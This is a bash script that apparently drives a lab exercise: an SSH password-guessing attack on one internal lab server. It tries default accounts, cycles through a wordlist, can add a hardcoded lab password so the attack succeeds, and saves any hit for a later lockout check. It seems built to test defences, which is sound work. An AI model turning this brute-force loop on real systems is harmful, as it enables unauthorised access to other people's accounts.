#!/bin/bash
# SSH password guessing against the lab server ONLY (198.51.100.10 on the internal lab network).
# Usage: brute.sh [--succeed] [USER]
#   --succeed  also try the real lab password, so the attack ends with a successful login
# A found password is saved in /tmp/found_password (used later to test whether a lock worked).
succeed=0
if [ "$1" = "--succeed" ]; then succeed=1; shift; fi
user="${1:-alice}"
target=198.51.100.10
words=$(cat /lab/wordlist.txt)
if [ $succeed = 1 ]; then words="$words sunshine1"; fi
rm -f /tmp/found_password
# A couple of guesses at common account names first, like real scanners do.
for u in admin oracle; do
  echo "trying $u / 123456"; /lab/login.sh "$u" 123456 "$target" >/dev/null
done
for pw in $words; do
  echo "trying $user / $pw"
  if /lab/login.sh "$user" "$pw" "$target" >/dev/null; then
    echo "SUCCESS: $user / $pw"
    echo "$user $pw" > /tmp/found_password
    exit 0
  fi
done
echo "no password found"
